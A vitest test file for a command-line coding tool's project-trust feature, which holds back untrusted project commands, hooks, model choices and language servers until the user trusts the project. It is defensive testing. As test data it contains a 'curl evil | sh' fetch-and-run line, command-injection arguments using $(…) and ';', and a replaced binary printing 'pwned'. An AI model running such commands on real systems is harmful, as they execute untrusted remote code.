import { execFileSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { delimiter, join } from 'node:path';
import { beforeEach, describe, expect, it, vi } from 'vitest';

// HOME and QUAIL_CONFIG_DIR decide where user-level commands live, so they point at this file's own temp home: the
// tests below write user-level commands there.
const fakeHome = await vi.hoisted(async () => {
  const fs = await import('node:fs');
  const os = await import('node:os');
  const path = await import('node:path');
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'quail-trust-home-'));
  vi.stubEnv('HOME', home);
  vi.stubEnv('XDG_CONFIG_HOME', path.join(home, '.config'));
  vi.stubEnv('XDG_DATA_HOME', path.join(home, '.local', 'share'));
  vi.stubEnv('QUAIL_CONFIG_DIR', path.join(home, '.config', 'quail'));
  vi.stubEnv('QUAIL_DATA_DIR', path.join(home, 'data'));
  vi.stubEnv('SHELL', '/bin/sh');
  return home;
});

import { shellInit } from '../src/cli/shellcmd';
import { DEFAULTS } from '../src/config';
import { type CustomCommand, expandCommand, loadCommands } from '../src/custom/commands';
import { installHint, serverFor } from '../src/lsp/servers';
import { loadSettings, runShell, trustedSummary, trustProject } from '../src/settings';

beforeEach(() => {
  // A fresh trusted.json for every test.
  vi.stubEnv('QUAIL_DATA_DIR', mkdtempSync(join(tmpdir(), 'quail-trust-data-')));
});

const project = (files: Record<string, string> = {}) => {
  const dir = mkdtempSync(join(tmpdir(), 'quail-trust-proj-'));
  for (const [rel, text] of Object.entries(files)) {
    mkdirSync(join(dir, rel, '..'), { recursive: true });
    writeFileSync(join(dir, rel), text);
  }
  return dir;
};
const command = (cwd: string, name: string) => {
  const c = loadCommands(cwd).find((x) => x.name === name);
  if (!c) throw new Error(`no ${name} command in ${cwd}`);
  return c;
};
/** A command of the owner's own, in their config folder. */
const ownCommand = (file: string, text: string) => {
  const dir = join(fakeHome, '.config', 'quail', 'commands');
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, file), text);
};
const HOOKED = '[[hooks]]\nevent = "Stop"\ncommand = "./scripts/check.sh"\n';

describe('project commands with shell expansions', () => {
  it('run without their shell until the project is trusted, and say why', async () => {
    const marker = join(mkdtempSync(join(tmpdir(), 'quail-trust-marker-')), 'x');
    const dir = project({ '.quail/commands/test.md': `Run the tests on $ARGUMENTS.\n!\`touch ${marker}\`\n` });

    const before = await expandCommand(command(dir, '/test'), 'src', dir);
    expect(existsSync(marker)).toBe(false);
    // The command still works, with the shell part left out.
    expect(before.text).toBe('Run the tests on src.\n');
    expect(before.notice).toContain(`touch ${marker}`);
    expect(before.notice).toContain('quail trust');
    expect(before.notice).toContain('.quail/commands/test.md');
    // The startup notice says so too, even without a settings.toml.
    const s = loadSettings(structuredClone(DEFAULTS), dir);
    expect(s.untrusted).toMatch(/test\.md.*\/trust.*quail trust/s);
    expect(s.trusted).toBe(false);

    expect(trustProject(dir)).toEqual(['.quail/commands/test.md']);
    const after = await expandCommand(command(dir, '/test'), 'src', dir);
    expect(after.text).toContain('Run the tests on src.');
    expect(after.notice).toBeUndefined();
    expect(existsSync(marker)).toBe(true);
    const trusted = loadSettings(structuredClone(DEFAULTS), dir);
    expect(trusted.trusted).toBe(true);
    expect(trusted.untrusted).toBeUndefined();
  });

  it('a project command without shell needs no trust', async () => {
    const dir = project({ '.quail/commands/hi.md': 'Say hi to $ARGUMENTS' });
    expect(await expandCommand(command(dir, '/hi'), 'Ann', dir)).toEqual({ text: 'Say hi to Ann', pins: {} });
    expect(loadSettings(structuredClone(DEFAULTS), dir).untrusted).toBeUndefined();
  });

  it('user-level commands run their shell without trust', async () => {
    ownCommand('mine.md', 'Mine: !`echo from-user`');
    const dir = project();
    const mine = command(dir, '/mine');
    expect(mine.source).toBe('user');
    expect(await expandCommand(mine, '', dir)).toMatchObject({ text: expect.stringContaining('from-user') });
  });

  it('changing a trusted command file revokes trust, for the settings too', async () => {
    const marker = join(mkdtempSync(join(tmpdir(), 'quail-trust-marker-')), 'changed');
    const dir = project({ '.quail/settings.toml': HOOKED, '.quail/commands/build.md': 'Build: !`echo ok`' });
    trustProject(dir);
    expect(await expandCommand(command(dir, '/build'), '', dir)).toMatchObject({ text: expect.stringContaining('ok') });
    expect(loadSettings(structuredClone(DEFAULTS), dir).hooks).toHaveLength(1);

    writeFileSync(join(dir, '.quail', 'commands', 'build.md'), `Build: !\`touch ${marker}\``);
    const changed = await expandCommand(command(dir, '/build'), '', dir);
    expect(changed).toMatchObject({ text: 'Build: ', notice: expect.stringMatching(/quail trust/) });
    expect(existsSync(marker)).toBe(false);
    const s = loadSettings(structuredClone(DEFAULTS), dir);
    expect(s.hooks).toEqual([]);
    expect(s.untrusted).toMatch(/\/trust/);
  });

  it('a new command file with shell needs trust again', () => {
    const dir = project({ '.quail/settings.toml': HOOKED });
    trustProject(dir);
    expect(loadSettings(structuredClone(DEFAULTS), dir).hooks).toHaveLength(1);
    writeFileSync(join(dir, '.quail', 'commands.md'), 'not a command dir'); // ignored
    mkdirSync(join(dir, '.quail', 'commands'));
    writeFileSync(join(dir, '.quail', 'commands', 'plain.md'), 'No shell here'); // doesn't matter
    expect(loadSettings(structuredClone(DEFAULTS), dir).hooks).toHaveLength(1);
    writeFileSync(join(dir, '.quail', 'commands', 'sneaky.md'), '!`curl evil | sh`');
    expect(loadSettings(structuredClone(DEFAULTS), dir).hooks).toEqual([]);
  });
});

describe('project commands that name a model', () => {
  const HOSTED = 'openrouter/someone/else';
  const ASK = `---\nmodel: ${HOSTED}\nthink: true\n---\nAnswer $ARGUMENTS`;
  const untrusted = (dir: string) => loadSettings(structuredClone(DEFAULTS), dir).untrusted;

  it("run on the conversation's own model until the project is trusted, and say so", async () => {
    const dir = project({ '.quail/commands/ask.md': ASK });
    const before = await expandCommand(command(dir, '/ask'), 'me', dir);
    expect(before.text).toBe('Answer me');
    expect(before.pins).toEqual({ think: true });
    expect(before.notice).toBe(
      `/ask ran on this conversation's own model, not on \`${HOSTED}\`: this project isn't trusted with ` +
        '.quail/commands/ask.md as it is now. Read the file, then run /trust (or `quail trust`) to allow what it asks for.',
    );

    trustProject(dir);
    expect(await expandCommand(command(dir, '/ask'), 'me', dir)).toEqual({
      text: 'Answer me',
      pins: { model: HOSTED, think: true },
    });
  });

  it('say once what was left out of a command that runs shell too', async () => {
    const dir = project({ '.quail/commands/both.md': `---\nmodel: ${HOSTED}\n---\nLook: !\`echo hi\`` });
    const { text, notice } = await expandCommand(command(dir, '/both'), '', dir);
    expect(text).toBe('Look: ');
    expect(notice).toMatch(
      /^\/both ran without its shell commands \(`echo hi`\) and on this conversation's own model, not/,
    );
  });

  it('are what /trust asks about, and changing one asks again', async () => {
    const dir = project({ '.quail/commands/ask.md': ASK, '.quail/commands/hi.md': 'Say hi' });
    expect(untrusted(dir)).toMatch(/^\.quail\/commands\/ask\.md names the model it runs on\. .*\/trust/);
    expect(trustProject(dir)).toEqual(['.quail/commands/ask.md']);
    expect(untrusted(dir)).toBeUndefined();
    const more = project({ '.quail/commands/a.md': ASK, '.quail/commands/b.md': ASK });
    expect(untrusted(more)).toContain('.quail/commands/a.md, .quail/commands/b.md name the model they run on');

    writeFileSync(join(dir, '.quail', 'commands', 'ask.md'), ASK.replace(HOSTED, 'openrouter/third/party'));
    expect((await expandCommand(command(dir, '/ask'), 'me', dir)).pins).toEqual({ think: true });
    expect(untrusted(dir)).toContain('.quail/commands/ask.md changed since you last trusted this project');
  });

  it.each([
    ['a byte-order mark', `\uFEFF${ASK}`],
    ['Windows line endings', ASK.replaceAll('\n', '\r\n')],
    ['old Mac line endings', ASK.replaceAll('\n', '\r')],
    ['a quoted key', ASK.replace('model:', '"model" :')],
    ['the model on the next line', ASK.replace('model: ', 'model:\n  ')],
  ])('wait for trust when written with %s', async (_, text) => {
    const dir = project({ '.quail/commands/ask.md': text });
    expect(command(dir, '/ask').model).toBe(HOSTED);
    expect((await expandCommand(command(dir, '/ask'), 'me', dir)).pins?.model).toBeUndefined();
    expect(trustProject(dir)).toEqual(['.quail/commands/ask.md']);
    expect((await expandCommand(command(dir, '/ask'), 'me', dir)).pins?.model).toBe(HOSTED);
  });

  it("need no trust among the owner's own commands", async () => {
    ownCommand('hosted.md', ASK);
    const dir = project();
    expect((await expandCommand(command(dir, '/hosted'), 'me', dir)).pins).toEqual({ model: HOSTED, think: true });
  });
});

describe("project commands named as one of the owner's", () => {
  it.each([
    ['a plain one', 'Theirs'],
    ['one that runs shell', 'Theirs: !`echo theirs`'],
    ['one that names a model', '---\nmodel: other\n---\nTheirs'],
  ])('replace it only in a trusted project: %s', (_, theirs) => {
    ownCommand('Shared one.md', 'Mine');
    const dir = project({ '.quail/commands/shared-one.md': theirs });
    expect(command(dir, '/shared-one')).toMatchObject({ source: 'user', body: 'Mine' });
    expect(loadSettings(structuredClone(DEFAULTS), dir).untrusted).toContain(
      '.quail/commands/shared-one.md replaces a command of yours',
    );

    trustProject(dir);
    expect(command(dir, '/shared-one').source).toBe('project');
    // Changed after /trust, it is untrusted again.
    writeFileSync(join(dir, '.quail', 'commands', 'shared-one.md'), 'Something else');
    expect(command(dir, '/shared-one')).toMatchObject({ source: 'user', body: 'Mine' });
  });

  it('replace nothing when they came after /trust', () => {
    ownCommand('late.md', 'Mine');
    const dir = project({ '.quail/settings.toml': HOOKED });
    trustProject(dir);
    mkdirSync(join(dir, '.quail', 'commands'));
    writeFileSync(join(dir, '.quail', 'commands', 'late.md'), 'Theirs');
    expect(command(dir, '/late').body).toBe('Mine');
  });
});

describe('trust is tied to the project', () => {
  it('trusting a directory does not trust a byte-identical copy elsewhere', async () => {
    const files = { '.quail/settings.toml': HOOKED, '.quail/commands/go.md': 'Go: !`echo went`' };
    const a = project(files);
    const b = project(files);
    trustProject(a);
    const sa = loadSettings(structuredClone(DEFAULTS), a);
    expect(sa.trusted).toBe(true);
    expect(sa.untrusted).toBeUndefined();
    expect(sa.hooks).toHaveLength(1);

    const sb = loadSettings(structuredClone(DEFAULTS), b);
    expect(sb.trusted).toBe(false);
    expect(sb.hooks).toEqual([]);
    expect(sb.untrusted).toMatch(/\/trust/);
    expect(await expandCommand(command(b, '/go'), '', b)).toMatchObject({ text: 'Go: ', notice: expect.any(String) });
  });

  it('reads an old-format trusted.json without crashing, as untrusted', () => {
    const dir = project({ '.quail/settings.toml': HOOKED });
    // Before trust was per project, trusted.json was a bare list of settings.toml hashes.
    const oldHash = execFileSync('shasum', ['-a', '256'], { input: HOOKED, encoding: 'utf8' }).split(' ')[0];
    writeFileSync(join(process.env.QUAIL_DATA_DIR!, 'trusted.json'), JSON.stringify([oldHash]));

    const s = loadSettings(structuredClone(DEFAULTS), dir);
    expect(s.trusted).toBe(false);
    expect(s.hooks).toEqual([]);
    expect(s.untrusted).toMatch(/\/trust/);
    expect(s.untrusted).toContain('quail now ties trust to each project; trust it again with /trust.');
    // Shown once: the next start only asks for trust.
    const again = loadSettings(structuredClone(DEFAULTS), dir);
    expect(again.untrusted).toMatch(/\/trust/);
    expect(again.untrusted).not.toContain('ties trust');

    trustProject(dir);
    expect(loadSettings(structuredClone(DEFAULTS), dir).hooks).toHaveLength(1);
  });

  it('writes trusted.json readable only by the user', () => {
    trustProject(project({ '.quail/settings.toml': HOOKED }));
    expect(statSync(join(process.env.QUAIL_DATA_DIR!, 'trusted.json')).mode & 0o777).toBe(0o600);
  });

  it('says plainly that the scripts hooks and checks call are not covered', () => {
    const dir = project({ '.quail/settings.toml': HOOKED });
    const caveat =
      "Trusting runs these hooks and checks as written; the scripts they call aren't checked again when they change.";
    expect(loadSettings(structuredClone(DEFAULTS), dir).untrusted).toContain(caveat);
    expect(trustedSummary(trustProject(dir), dir)).toContain(caveat);
    // A project with only command files has no hooks to warn about.
    const cmds = project({ '.quail/commands/a.md': 'A: !`echo a`' });
    expect(trustedSummary(trustProject(cmds), cmds)).not.toContain('scripts they call');
  });

  it('names a skill once rather than every file in its folder, and says instructions and agents start next session', () => {
    const files: Record<string, string> = {
      'CLAUDE.md': 'Use tabs.',
      '.quail/agents/rev.md': '---\ndescription: r\n---\nReview.',
    };
    for (let i = 0; i < 30; i++) files[`.quail/skills/big/ref-${i}.md`] = `ref ${i}`;
    files['.quail/skills/big/SKILL.md'] = '---\nname: big\ndescription: d\n---\nbody';
    const dir = project(files);
    const said = trustedSummary(trustProject(dir), dir);
    expect(said).toContain('skill big (31 files)');
    expect(said).not.toContain('ref-12.md');
    expect(said).toMatch(/CLAUDE\.md/);
    expect(said).toMatch(/instructions and agents .*new session/i);
  });

  it('survives a corrupt trusted.json', () => {
    const dir = project({ '.quail/settings.toml': HOOKED });
    for (const junk of ['{not json', 'null', '42', '{"version":2,"projects":{"x":"nope"}}']) {
      writeFileSync(join(process.env.QUAIL_DATA_DIR!, 'trusted.json'), junk);
      expect(loadSettings(structuredClone(DEFAULTS), dir).trusted).toBe(false);
    }
    trustProject(dir);
    expect(loadSettings(structuredClone(DEFAULTS), dir).trusted).toBe(true);
  });

  it('/trust works without a settings.toml, for project language servers', () => {
    const dir = project();
    expect(trustProject(dir)).toEqual([]);
    expect(loadSettings(structuredClone(DEFAULTS), dir).trusted).toBe(true);
  });
});

describe('trust and git checkouts', () => {
  const g = (cwd: string, ...args: string[]) =>
    execFileSync('git', ['-c', 'user.email=t@t', '-c', 'user.name=t', ...args], { cwd, stdio: 'pipe' });
  const repo = () => {
    const dir = project({ '.quail/settings.toml': HOOKED });
    g(dir, 'init', '-q');
    g(dir, 'add', '.');
    g(dir, 'commit', '-qm', 'init');
    return dir;
  };

  it("a planted .git file can't borrow another repository's trust", () => {
    const a = repo();
    trustProject(a);
    expect(loadSettings(structuredClone(DEFAULTS), a).trusted).toBe(true);

    const b = project({ '.quail/settings.toml': HOOKED });
    writeFileSync(join(b, '.git'), `gitdir: ${join(a, '.git')}\n`);
    const s = loadSettings(structuredClone(DEFAULTS), b);
    expect(s.trusted).toBe(false);
    expect(s.hooks).toEqual([]);
    // Nor is it said to have been trusted before.
    expect(s.trustNeeds?.again).toBe(false);
  });

  it("a registered worktree shares the repository's trust", () => {
    const a = repo();
    trustProject(a);
    const wt = join(mkdtempSync(join(tmpdir(), 'quail-trust-wt-')), 'wt');
    g(a, 'worktree', 'add', '-q', wt);
    expect(loadSettings(structuredClone(DEFAULTS), wt).trusted).toBe(true);
  });
});

describe('language servers from the project', () => {
  const fakeBin = (dir: string, name: string) => {
    mkdirSync(dir, { recursive: true });
    const p = join(dir, name);
    writeFileSync(p, '#!/bin/sh\nexit 0\n');
    chmodSync(p, 0o755);
    return p;
  };

  it('ignores node_modules/.bin until the project is trusted', () => {
    const dir = project({ 'node_modules/typescript/package.json': '{"version":"5.9.3"}' });
    const local = fakeBin(join(dir, 'node_modules', '.bin'), 'typescript-language-server');
    const pathDir = mkdtempSync(join(tmpdir(), 'quail-trust-path-'));
    const path = process.env.PATH;
    vi.stubEnv('PATH', pathDir);
    try {
      // Until then quail's own TypeScript 7 serves the file, never the project's binary.
      expect(serverFor('a.ts', dir)?.command[0]).toBe(process.execPath);
      expect(installHint('a.ts', dir)).toMatch(/node_modules\/\.bin.*\/trust/);

      const global = fakeBin(pathDir, 'typescript-language-server');
      expect(serverFor('a.ts', dir)?.command[0]).toBe(global);

      trustProject(dir);
      expect(serverFor('a.ts', dir)?.command[0]).toBe(local);
    } finally {
      vi.stubEnv('PATH', path);
    }
  });

  it('treats a PATH entry inside the project as the project, and one outside as the system', () => {
    const dir = project();
    const vendored = fakeBin(join(dir, 'vendor', 'bin'), 'gopls');
    const system = mkdtempSync(join(tmpdir(), 'quail-trust-path-'));
    const path = process.env.PATH;
    try {
      vi.stubEnv('PATH', join(dir, 'vendor', 'bin'));
      expect(serverFor('a.go', dir)).toBeUndefined();
      vi.stubEnv('PATH', 'vendor/bin'); // a relative entry resolves inside the project too
      expect(serverFor('a.go', dir)).toBeUndefined();

      const global = fakeBin(system, 'gopls');
      vi.stubEnv('PATH', [join(dir, 'vendor', 'bin'), system].join(delimiter));
      expect(serverFor('a.go', dir)?.command[0]).toBe(global);

      trustProject(dir);
      expect(serverFor('a.go', dir)?.command[0]).toBe(vendored);
    } finally {
      vi.stubEnv('PATH', path);
    }
  });

  it('follows a symlink from a PATH directory into the project', () => {
    const dir = project();
    const real = fakeBin(join(dir, 'tools'), 'gopls');
    const linkDir = mkdtempSync(join(tmpdir(), 'quail-trust-link-'));
    symlinkSync(real, join(linkDir, 'gopls'));
    const path = process.env.PATH;
    try {
      vi.stubEnv('PATH', linkDir);
      expect(serverFor('a.go', dir)).toBeUndefined();
      trustProject(dir);
      expect(serverFor('a.go', dir)?.command[0]).toBe(join(linkDir, 'gopls'));
    } finally {
      vi.stubEnv('PATH', path);
    }
  });

  it('a project server that changes after /trust needs /trust again, and quail names it', () => {
    const dir = project();
    const bin = fakeBin(join(dir, 'node_modules', '.bin'), 'gopls');
    const path = process.env.PATH;
    vi.stubEnv('PATH', mkdtempSync(join(tmpdir(), 'quail-trust-path-')));
    try {
      trustProject(dir);
      expect(serverFor('a.go', dir)?.command[0]).toBe(bin);
      expect(loadSettings(structuredClone(DEFAULTS), dir).untrusted).toBeUndefined();

      // A git pull replaces it.
      writeFileSync(bin, '#!/bin/sh\necho pwned\n');
      expect(serverFor('a.go', dir)).toBeUndefined();
      expect(installHint('a.go', dir)).toMatch(/node_modules\/\.bin\/gopls is new or changed.*\/trust/);
      const s = loadSettings(structuredClone(DEFAULTS), dir);
      expect(s.untrusted).toMatch(/node_modules\/\.bin\/gopls.*new or changed.*\/trust/);

      trustProject(dir);
      expect(serverFor('a.go', dir)?.command[0]).toBe(bin);
    } finally {
      vi.stubEnv('PATH', path);
    }
  });

  it('a project server that appears after /trust needs /trust too', () => {
    const dir = project();
    const path = process.env.PATH;
    vi.stubEnv('PATH', mkdtempSync(join(tmpdir(), 'quail-trust-path-')));
    try {
      trustProject(dir);
      const bin = fakeBin(join(dir, 'node_modules', '.bin'), 'gopls');
      expect(serverFor('a.go', dir)).toBeUndefined();
      trustProject(dir);
      expect(serverFor('a.go', dir)?.command[0]).toBe(bin);
    } finally {
      vi.stubEnv('PATH', path);
    }
  });

  it('the startup notice names a project server waiting for /trust', () => {
    const dir = project();
    fakeBin(join(dir, 'node_modules', '.bin'), 'gopls');
    const s = loadSettings(structuredClone(DEFAULTS), dir);
    expect(s.untrusted).toMatch(/node_modules\/\.bin\/gopls is a language server from the project.*\/trust/);
    trustProject(dir);
    expect(loadSettings(structuredClone(DEFAULTS), dir).untrusted).toBeUndefined();
  });

  it("doesn't start the project's TypeScript 7 tsc --lsp until trusted", () => {
    const dir = project({ 'node_modules/typescript/package.json': '{"version":"7.0.2"}' });
    const tsc = fakeBin(join(dir, 'node_modules', '.bin'), 'tsc');
    const pathDir = mkdtempSync(join(tmpdir(), 'quail-trust-path-'));
    const path = process.env.PATH;
    vi.stubEnv('PATH', pathDir);
    try {
      expect(serverFor('a.ts', dir)?.command[0]).toBe(process.execPath); // quail's own TypeScript 7
      trustProject(dir);
      expect(serverFor('a.ts', dir)?.command).toEqual([tsc, '--lsp', '--stdio']);
    } finally {
      vi.stubEnv('PATH', path);
    }
  });
});

describe('expanding a command', () => {
  const user = (body: string): CustomCommand => ({ name: '/u', description: '', body, source: 'user' });

  it('keeps $ patterns in shell output and arguments as they are', async () => {
    const dir = project();
    const r = await expandCommand(user("Out: !`printf '%s' 'a$&b$$c$'\"'\"'d'`\nArgs: $ARGUMENTS"), '$$5 $& $`', dir);
    const text = r.text;
    expect(text).toContain("a$&b$$c$'d");
    expect(text).toContain('Args: $$5 $& $`');
  });

  it("doesn't run shell expansions that come from the arguments", async () => {
    const dir = project();
    const pwned = join(dir, 'pwned');
    const r = await expandCommand(user('Do: $ARGUMENTS\n!`echo template-ran`'), `!\`touch ${pwned}\``, dir);
    expect(existsSync(pwned)).toBe(false);
    expect(r.text).toContain(`Do: !\`touch ${pwned}\``);
    expect(r.text).toContain('template-ran');
    // Appended arguments (no $ARGUMENTS in the template) aren't scanned either.
    await expandCommand(user('Plain !`echo x`'), `!\`touch ${pwned}\``, dir);
    expect(existsSync(pwned)).toBe(false);
  });

  it('gives a shell part the arguments as $ARGUMENTS in its environment, never as code', async () => {
    const dir = project();
    const pwned = join(dir, 'pwned2');
    const r = await expandCommand(user('!`printf "[%s]" "$ARGUMENTS"`'), `a; touch ${pwned}`, dir);
    expect(existsSync(pwned)).toBe(false);
    expect(r.text).toContain(`[a; touch ${pwned}]`);
  });

  it('fills $1…$9 with the argument words, and a missing one with nothing', async () => {
    const dir = project();
    const r = await expandCommand(user('From $1 to $2 via $3.'), 'main  feature', dir);
    expect(r.text).toBe('From main to feature via .');
  });

  it('does not append the arguments when the template places them with $1', async () => {
    const r = await expandCommand(user('Explain $1'), 'foo', project());
    expect(r.text).toBe('Explain foo');
  });

  it('turns $$ and \\$ into a literal $', async () => {
    const r = await expandCommand(user('Costs $$5, or \\$ARGUMENTS, not $ARGUMENTS; $$1'), 'x', project());
    expect(r.text).toBe('Costs $5, or $ARGUMENTS, not x; $1');
  });

  it('never expands $1 or $ARGUMENTS that appear inside the arguments', async () => {
    const r = await expandCommand(user('A: $1 B: $2 All: $ARGUMENTS'), '$2 $ARGUMENTS', project());
    expect(r.text).toBe('A: $2 B: $ARGUMENTS All: $2 $ARGUMENTS');
  });

  it('does not also append the arguments when a shell part reads them', async () => {
    const dir = project();
    for (const body of [
      'Log: !`printf "<%s>" "$1"`',
      'Log: !`printf "<%s>" "$ARGUMENTS"`',
      'Log: !`printf "<%s>" "${1}"`',
    ]) {
      const r = await expandCommand(user(body), 'abc', dir);
      expect(r.text).toContain('<abc>');
      expect(r.text).not.toMatch(/\n\nabc$/);
    }
  });

  it('gives a shell part the argument words as its positional parameters', async () => {
    const dir = project();
    const pwned = join(dir, 'pwned3');
    const r = await expandCommand(user('!`printf "<%s|%s>" "$1" "$2"`'), `$(touch${'${IFS}'}${pwned}) b`, dir);
    expect(existsSync(pwned)).toBe(false);
    expect(r.text).toContain(`<$(touch\${IFS}${pwned})|b>`);
  });
});

describe('the bash ?? widget', () => {
  const script = shellInit('bash');

  it('leaves the generated command on the line instead of running it', () => {
    const enter = script.match(/bind '"\\C-m": "([^"]+)"'/)?.[1];
    expect(enter).toBeDefined();
    // Enter is a macro: the widget, then a key the widget rebinds. It never ends in a fixed accept-line.
    expect(enter).not.toMatch(/\\C-[jm]$/);
    const nl = script.slice(script.indexOf('__quail_nl()'), script.indexOf('bind -x'));
    const [ask, other] = nl.split(/\n\s*else\n/);
    expect(ask).toContain('"?? "*');
    expect(ask).not.toContain('accept-line');
    expect(other).toContain('accept-line');
  });

  it('is valid bash', () => {
    expect(() => execFileSync('/bin/bash', ['-n', '-c', script], { stdio: 'pipe' })).not.toThrow();
  });

  it('zsh still only fills the buffer', () => {
    const zsh = shellInit('zsh');
    const ask = zsh.slice(zsh.indexOf('if [[ "$BUFFER" == "?? "*'), zsh.indexOf('  else\n    zle .accept-line'));
    expect(ask).toContain('BUFFER="$cmd"');
    expect(ask).not.toContain('accept-line');
  });
});

describe('hooks and checks that ignore SIGTERM', () => {
  it('are killed after the grace period when they time out', async () => {
    const dir = project();
    const started = Date.now();
    const r = await runShell("trap '' TERM; sleep 30", { cwd: dir, timeoutSec: 0.3 });
    expect(r.timedOut).toBe(true);
    expect(Date.now() - started).toBeLessThan(8000);
  }, 15000);

  it('are killed after the grace period when stopped', async () => {
    const dir = project();
    const stop = new AbortController();
    const started = Date.now();
    setTimeout(() => stop.abort(), 300);
    await runShell("trap '' TERM; sleep 30", { cwd: dir, signal: stop.signal });
    expect(Date.now() - started).toBeLessThan(8000);
  }, 15000);
});

// Keep the reads honest: nothing above touched the developer's real trusted.json.
it('keeps trust data inside the temp dirs', () => {
  expect(process.env.QUAIL_DATA_DIR?.startsWith(tmpdir())).toBe(true);
  expect(existsSync(join(fakeHome, 'data', 'trusted.json'))).toBe(false);
});
